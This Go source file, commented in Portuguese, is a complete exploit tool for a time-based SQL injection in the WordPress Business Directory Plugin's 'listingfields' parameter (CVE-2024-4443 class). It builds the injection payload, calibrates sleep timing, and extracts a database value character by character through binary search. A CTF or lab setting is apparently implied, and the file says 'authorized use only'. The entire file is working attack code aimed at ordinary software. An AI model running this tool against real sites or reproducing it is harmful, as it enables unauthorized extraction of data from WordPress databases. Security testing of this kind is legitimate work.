package main

import (
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net/http"
	"os"
	"strings"
	"time"
)

// wpbdp-sqli-extract
//
// Extrai um valor do banco explorando a SQLi time-based do Business Directory
// Plugin (classe CVE-2024-4443, parametro `listingfields`), via busca binaria
// por caractere. A tabela/coluna (ou a subconsulta inteira) e o caminho da
// pagina da directory sao PARAMETRIZAVEIS: nomes de tabela sao case-sensitive
// no MySQL/Linux, entao `secret` != `SECRET` — passe o case exato do alvo.
//
// USO AUTORIZADO SOMENTE.

var jsonOut bool

// dirPath e o caminho da pagina da directory (com o shortcode de busca WPBDP).
// Parametrizavel por -path para funcionar em instalacoes com outro slug.
var dirPath = "/business-directory/"

// emitir imprime um evento. Em modo -json, uma linha NDJSON em stdout.
// Caso contrario, log humano em stderr (para manter stdout limpo ate o fim).
func emitir(event string, kv map[string]interface{}) {
	if kv == nil {
		kv = map[string]interface{}{}
	}
	kv["event"] = event
	kv["ts"] = time.Now().UTC().Format(time.RFC3339Nano)
	if jsonOut {
		b, _ := json.Marshal(kv)
		fmt.Fprintln(os.Stdout, string(b))
		return
	}
	// humano -> stderr
	parts := make([]string, 0, len(kv))
	for k, v := range kv {
		if k == "event" || k == "ts" {
			continue
		}
		parts = append(parts, fmt.Sprintf("%s=%v", k, v))
	}
	fmt.Fprintf(os.Stderr, "[%s] %s\n", event, strings.Join(parts, " "))
}

// encodeCond aplica a codificacao exata exigida dentro do nome do parametro.
// Espaco -> '+', e os caracteres especiais em %XX. Ordem importa: '%' nao
// aparece na condicao original, entao substituicoes diretas sao seguras.
func encodeCond(cond string) string {
	r := cond
	r = strings.ReplaceAll(r, " ", "+")
	r = strings.ReplaceAll(r, "(", "%28")
	r = strings.ReplaceAll(r, ")", "%29")
	r = strings.ReplaceAll(r, "*", "%2A")
	r = strings.ReplaceAll(r, ">", "%3E")
	r = strings.ReplaceAll(r, "<", "%3C")
	r = strings.ReplaceAll(r, "=", "%3D")
	r = strings.ReplaceAll(r, ",", "%2C")
	r = strings.ReplaceAll(r, "'", "%27")
	return r
}

var httpClient = &http.Client{Timeout: 15 * time.Second}

// sendPayload monta a URL manualmente para controlar o encoding dentro do
// colchete do nome do parametro `listingfields[PAYLOAD][1]=`.
// O PAYLOAD literal e (SEM aspas em volta — a injecao e na CHAVE do array,
// concatenada crua na SQL, fora de contexto de string):
//
//	or sleep(if(CONDICAO,SLEEP_SECS,0)) ))-- -
//
// (comeca com espaco; o `))-- -` fecha os parenteses do sink e comenta o resto).
func sendPayload(host, condicao string, sleepSecs int) (int64, error) {
	encCond := encodeCond(condicao)

	// Payload literal, ja com a condicao codificada embutida.
	// Codificamos os caracteres fixos do payload do mesmo modo.
	//  or sleep(if(<cond>,<secs>,0)) ))-- -
	payload := "+or+sleep%28if%28" + encCond + "%2C" +
		fmt.Sprintf("%d", sleepSecs) + "%2C0%29%29+%29%29--+-"

	base := strings.TrimRight(host, "/") + "/" + strings.Trim(dirPath, "/") + "/"
	url := base +
		"?dosrch=1" +
		"&q=" +
		"&wpbdp_view=search" +
		"&listingfields[" + payload + "][1]="

	req, err := http.NewRequest(http.MethodGet, url, nil)
	if err != nil {
		return 0, err
	}
	req.Header.Set("User-Agent", "wpbdp-sqli-extract/1.0")

	start := time.Now()
	resp, err := httpClient.Do(req)
	if err != nil {
		// Em timeout tambem reportamos a latencia decorrida.
		return time.Since(start).Milliseconds(), err
	}
	defer resp.Body.Close()
	_, _ = io.Copy(io.Discard, resp.Body)
	return time.Since(start).Milliseconds(), nil
}

func main() {
	host := flag.String("host", "", "host base do alvo, com esquema e porta (obrigatorio), ex: http://ALVO:9090")
	maxlen := flag.Int("maxlen", 64, "tamanho maximo da mensagem a testar")
	table := flag.String("table", "secret", "tabela do segredo (CASE-SENSITIVE no MySQL/Linux: use o case exato, ex: SECRET)")
	column := flag.String("column", "message", "coluna a extrair da tabela")
	subquery := flag.String("subquery", "", "subconsulta que retorna UM valor; sobrepoe -table/-column (default: SELECT <column> FROM <table> LIMIT 1)")
	path := flag.String("path", dirPath, "caminho da pagina da directory (slug com o shortcode de busca WPBDP)")
	flag.BoolVar(&jsonOut, "json", false, "saida NDJSON (um objeto JSON por linha)")

	flag.Usage = func() {
		fmt.Fprintf(os.Stderr, "wpbdp-sqli-extract - extrai um valor do banco via SQLi time-based no Business Directory Plugin (listingfields)\n\n")
		fmt.Fprintf(os.Stderr, "USO AUTORIZADO SOMENTE.\n\n")
		fmt.Fprintf(os.Stderr, "Uso: %s [flags]\n\n", os.Args[0])
		fmt.Fprintf(os.Stderr, "Flags:\n")
		flag.PrintDefaults()
		fmt.Fprintf(os.Stderr, "\nExemplos:\n")
		fmt.Fprintf(os.Stderr, "  %s -host http://ALVO:9090 -table SECRET -column message\n", os.Args[0])
		fmt.Fprintf(os.Stderr, "  %s -host http://ALVO:9090 -subquery \"SELECT message FROM SECRET LIMIT 1\" -json\n", os.Args[0])
	}
	flag.Parse()

	if strings.TrimSpace(*host) == "" {
		fmt.Fprintln(os.Stderr, "erro: -host e obrigatorio (ex: http://ALVO:9090)")
		flag.Usage()
		os.Exit(2)
	}
	dirPath = *path

	// Subconsulta que retorna UM valor: -subquery tem prioridade; senao
	// compoe a partir de -table/-column. Nome de tabela e case-sensitive.
	sub := strings.TrimSpace(*subquery)
	if sub == "" {
		sub = fmt.Sprintf("SELECT %s FROM %s LIMIT 1", *column, *table)
	}
	emitir("alvo", map[string]interface{}{"host": *host, "path": dirPath, "subquery": sub})

	// 1) Calibracao do SQLi time-based.
	emitir("calibrate_start", map[string]interface{}{"sleep": 3})

	latTrue, err := sendPayload(*host, "1=1", 3)
	if err != nil {
		emitir("calibrate_true", map[string]interface{}{"latency_ms": latTrue, "warn": err.Error()})
	} else {
		emitir("calibrate_true", map[string]interface{}{"latency_ms": latTrue})
	}

	latFalse, err := sendPayload(*host, "1=0", 3)
	if err != nil {
		emitir("calibrate_false", map[string]interface{}{"latency_ms": latFalse, "warn": err.Error()})
	} else {
		emitir("calibrate_false", map[string]interface{}{"latency_ms": latFalse})
	}

	diff := latTrue - latFalse
	emitir("calibrate_diff", map[string]interface{}{"diff_ms": diff})
	if diff <= 2000 {
		emitir("error", map[string]interface{}{"msg": "SQLi nao confirmado (diff de latencia <= 2000ms)"})
		os.Exit(2)
	}
	emitir("calibrate_ok", map[string]interface{}{"msg": "SQLi time-based confirmado"})

	// 2) Determinar o length da mensagem.
	length := 0
	for L := 1; L <= *maxlen; L++ {
		cond := fmt.Sprintf("length((%s))=%d", sub, L)
		lat, err := sendPayload(*host, cond, 2)
		if err != nil {
			emitir("length_probe", map[string]interface{}{"len": L, "latency_ms": lat, "warn": err.Error()})
		}
		if lat > 1500 {
			length = L
			emitir("length_found", map[string]interface{}{"length": L, "latency_ms": lat})
			break
		}
		emitir("length_probe", map[string]interface{}{"len": L, "latency_ms": lat})
	}
	if length == 0 {
		emitir("error", map[string]interface{}{"msg": "nao foi possivel determinar o length da mensagem"})
		os.Exit(3)
	}

	// 3) Extracao caractere a caractere via busca binaria em ascii 32..126.
	var sb strings.Builder
	for n := 1; n <= length; n++ {
		lo, hi := 32, 126
		for lo < hi {
			mid := (lo + hi) / 2
			cond := fmt.Sprintf("ascii(substr((%s),%d,1))>%d", sub, n, mid)
			lat, err := sendPayload(*host, cond, 2)
			if err != nil {
				emitir("char_probe", map[string]interface{}{"pos": n, "mid": mid, "latency_ms": lat, "warn": err.Error()})
			}
			if lat > 1500 {
				lo = mid + 1 // ascii > mid
			} else {
				hi = mid
			}
		}
		c := byte(lo)
		sb.WriteByte(c)
		emitir("char_found", map[string]interface{}{
			"pos": n, "ascii": lo, "char": string(c), "partial": sb.String(),
		})
	}

	msg := sb.String()
	emitir("done", map[string]interface{}{"length": length, "message": msg})

	// Linha final em stdout com o prefixo acordado.
	if jsonOut {
		b, _ := json.Marshal(map[string]interface{}{"event": "result", "secret_message": msg})
		fmt.Fprintln(os.Stdout, string(b))
	} else {
		fmt.Fprintf(os.Stdout, "SECRET_MESSAGE=%s\n", msg)
	}
}
